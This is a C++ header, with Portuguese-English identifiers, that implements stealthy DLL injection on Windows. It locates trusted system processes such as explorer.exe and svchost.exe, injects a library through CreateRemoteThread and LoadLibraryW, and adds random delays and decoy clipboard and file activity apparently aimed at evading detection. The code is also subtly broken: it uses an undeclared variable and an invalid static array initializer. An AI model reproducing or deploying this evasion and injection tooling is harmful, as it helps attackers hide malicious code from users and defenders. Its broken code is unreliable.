#pragma once
#include <windows.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <vector>
#include <string>

namespace ProcessSpoofing {

    class LegitimateProcessList {
    public:
        static const wchar_t* PROCESSES_TO_SPOOF[] = {
            L"explorer.exe",
            L"svchost.exe",
            L"dwm.exe",
            L"SearchIndexer.exe",
            L"csrss.exe",
            L"conhost.exe"
        };

        static constexpr int NUM_PROCESSES = sizeof(PROCESSES_TO_SPOOF) / sizeof(PROCESSES_TO_SPOOF[0]);

        static DWORD FindLegitimateProcess() {
            HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (hSnap == INVALID_HANDLE_VALUE) return 0;

            PROCESSENTRY32W pe = {sizeof(pe)};
            std::vector<DWORD> candidatos;

            if (Process32FirstW(hSnap, &pe)) {
                do {
                    std::wstring nome = pe.szExeFile;
                    for (auto& c : nome) c = towlower(c);

                    for (int i = 0; i < NUM_PROCESSES; i++) {
                        std::wstring spoofName = PROCESSES_TO_SPOOF[i];
                        for (auto& c : nomeDesfarcar) c = towlower(c);

                        if (nome == nomeDesfarcar) {
                            candidatos.push_back(pe.th32ProcessID);
                            break;
                        }
                    }
                } while (Process32NextW(hSnap, &pe));
            }

            CloseHandle(hSnap);

            if (!candidatos.empty()) {
                return candidatos[candidatos.size() / 2];
            }

            return 0;
        }

        static DWORD AchaExplorer() {
            HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (hSnap == INVALID_HANDLE_VALUE) return 0;

            PROCESSENTRY32W pe = {sizeof(pe)};

            if (Process32FirstW(hSnap, &pe)) {
                do {
                    if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                        CloseHandle(hSnap);
                        return pe.th32ProcessID;
                    }
                } while (Process32NextW(hSnap, &pe));
            }

            CloseHandle(hSnap);
            return 0;
        }

        static DWORD AchaSvcHost() {
            HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (hSnap == INVALID_HANDLE_VALUE) return 0;

            PROCESSENTRY32W pe = {sizeof(pe)};
            DWORD primeiraSvchost = 0;

            if (Process32FirstW(hSnap, &pe)) {
                do {
                    if (_wcsicmp(pe.szExeFile, L"svchost.exe") == 0) {
                        if (!primeiraSvchost) primeiraSvchost = pe.th32ProcessID;
                        CloseHandle(hSnap);
                        return pe.th32ProcessID;
                    }
                } while (Process32NextW(hSnap, &pe));
            }

            CloseHandle(hSnap);
            return primeiraSvchost;
        }
    };

    class InjecaoSilenciosa {
    public:

        static bool InjetaViaExportFunction(DWORD pidAlvo, const wchar_t* caminhos) {
            HANDLE hProcess = OpenProcess(
                PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD,
                FALSE, pidAlvo
            );
            if (!hProcess) return false;

            LPVOID enderecoCaminho = VirtualAllocEx(hProcess, nullptr,
                (wcslen(caminhos) + 1) * sizeof(wchar_t),
                MEM_COMMIT, PAGE_READWRITE
            );
            if (!enderecoCaminho) {
                CloseHandle(hProcess);
                return false;
            }

            if (!WriteProcessMemory(hProcess, enderecoCaminho, (void*)caminhos,
                                    (wcslen(caminhos) + 1) * sizeof(wchar_t), nullptr)) {
                VirtualFreeEx(hProcess, enderecoCaminho, 0, MEM_RELEASE);
                CloseHandle(hProcess);
                return false;
            }

            LPVOID enderecoLoadLib = GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW");
            if (!enderecoLoadLib) {
                VirtualFreeEx(hProcess, enderecoCaminho, 0, MEM_RELEASE);
                CloseHandle(hProcess);
                return false;
            }

            HANDLE hThread = CreateRemoteThread(hProcess, nullptr, 0,
                                               (LPTHREAD_START_ROUTINE)enderecoLoadLib,
                                               enderecoCaminho, 0, nullptr);
            if (!hThread) {
                VirtualFreeEx(hProcess, enderecoCaminho, 0, MEM_RELEASE);
                CloseHandle(hProcess);
                return false;
            }

            WaitForSingleObject(hThread, INFINITE);
            CloseHandle(hThread);
            VirtualFreeEx(hProcess, enderecoCaminho, 0, MEM_RELEASE);
            CloseHandle(hProcess);

            return true;
        }

        static void DelayAleatorio() {
            LARGE_INTEGER li;
            QueryPerformanceCounter(&li);
            uint32_t delay = (li.LowPart % 3000) + 500;
            Sleep(delay);
        }

        static void SimulaOperacoesNormais() {

            if (OpenClipboard(NULL)) {
                GetClipboardData(CF_TEXT);
                CloseClipboard();
            }

            WIN32_FIND_DATAW findData;
            HANDLE hFind = FindFirstFileW(L"C:\\Windows\\*.txt", &findData);
            if (hFind != INVALID_HANDLE_VALUE) {
                FindClose(hFind);
            }

            SYSTEM_INFO si;
            GetSystemInfo(&si);
        }
    };
}
